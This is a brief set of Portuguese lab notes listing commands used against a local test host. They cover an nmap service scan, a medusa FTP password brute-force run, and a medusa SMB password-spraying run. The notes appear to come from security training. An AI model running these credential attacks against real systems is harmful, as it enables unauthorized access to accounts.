# Comandos Utilizados no Laboratório

## Scan de serviços

nmap -sV 192.168.56.101

---

## Ataque brute force FTP

medusa -h 192.168.56.101 -u msfadmin -P wordlist.txt -M ftp

---

## Ataque password spraying SMB

medusa -h 192.168.56.101 -U users.txt -p 123456 -M smbnt
